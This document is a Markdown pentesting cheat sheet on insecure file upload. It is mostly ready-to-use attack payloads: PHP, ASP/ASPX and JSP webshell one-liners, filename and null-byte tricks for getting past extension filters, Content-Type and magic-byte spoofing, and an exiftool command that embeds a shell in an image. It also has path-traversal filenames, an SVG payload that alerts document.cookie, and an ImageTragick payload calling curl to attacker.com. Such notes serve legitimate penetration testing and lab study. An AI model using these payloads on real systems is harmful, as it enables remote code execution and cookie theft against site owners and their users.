# 📁 File Upload Vulnerabilities

## Overview

Insecure file upload allows attackers to upload malicious files (webshells, malware, SVG XSS) to a server. The impact ranges from stored XSS to full Remote Code Execution.

---

## Web Shell Payloads

### PHP Webshell

```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_REQUEST['cmd']); ?>
<?php passthru($_GET['c']); ?>

# Minimal one-liner
<?=`$_GET[0]`?>
```

### ASP / ASPX Webshell

```asp
<% eval request("cmd") %>
```

```aspx
<%@ Page Language="C#" %>
<% System.Diagnostics.Process.Start("cmd.exe", "/c " + Request["cmd"]); %>
```

### JSP Webshell

```jsp
<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>
```

---

## Bypassing Extension Filters (Blacklist)

```
# PHP alternatives
.php3, .php4, .php5, .php7, .phtml, .phar, .phps, .shtml

# ASP alternatives
.asp, .aspx, .asa, .cer, .ashx, .asmx

# Double extensions
shell.php.jpg
shell.jpg.php

# Case variation
shell.PHP
shell.PhP

# Null byte injection (old PHP)
shell.php%00.jpg
shell.php\x00.jpg

# Special characters
shell.php;.jpg
shell.php%20.jpg
shell.php%0a.jpg
```

---

## Bypassing MIME / Content-Type Checks

Change `Content-Type` header in the request:

```
Content-Type: image/jpeg
Content-Type: image/png
Content-Type: image/gif
```

While keeping the malicious file extension/content.

---

## Magic Bytes Bypass

Prepend image magic bytes to a PHP file so MIME detection passes:

```
# JPEG magic bytes: FF D8 FF
# PNG magic bytes: 89 50 4E 47

# Add to file start
echo -e '\xFF\xD8\xFF' > shell.php && echo '<?php system($_GET["cmd"]); ?>' >> shell.php

# Or embed PHP in EXIF data of a real JPG
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o shell.jpg.php
```

---

## Path Traversal in Upload

```
filename="../../shell.php"
filename="../../var/www/html/shell.php"
```

---

## Uploaded File Location Guessing

After upload, try to access:

```
/uploads/shell.php
/files/shell.php
/media/shell.php
/static/uploads/shell.php
/images/shell.php
/assets/uploads/shell.php
/user/uploads/shell.php
```

---

## SVG XSS via File Upload

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)">
  <circle cx="50" cy="50" r="40"/>
</svg>
```

Upload as `.svg` — when accessed, executes JS in victim's browser.

---

## XXE via SVG/Office Upload

See [XXE notes](../../web-vulnerabilities/xxe/README.md) for full payloads.

---

## ImageTragick (CVE-2016-3714)

Old ImageMagick vulnerability triggered by malicious image files:

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.0/x)|curl http://attacker.com'
pop graphic-context
```

Save as `.mvg` or `.svg` and upload.

---

## Checklist

- [ ] Try uploading a PHP webshell with `.php` extension
- [ ] Try extension variations (`.php5`, `.phtml`, `.phar`)
- [ ] Try double extension (`shell.jpg.php`)
- [ ] Try null byte (`shell.php%00.jpg`)
- [ ] Change `Content-Type` to `image/jpeg` with PHP content
- [ ] Add JPEG magic bytes to start of PHP file
- [ ] Try SVG upload for XSS
- [ ] Try path traversal in filename
- [ ] Guess/brute-force upload directory
- [ ] Check if `.htaccess` upload is allowed

---

## References

- [PortSwigger File Upload Labs](https://portswigger.net/web-security/file-upload)
- [PayloadsAllTheThings - File Upload](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
- [HackTricks - File Upload](https://book.hacktricks.xyz/pentesting-web/file-upload)
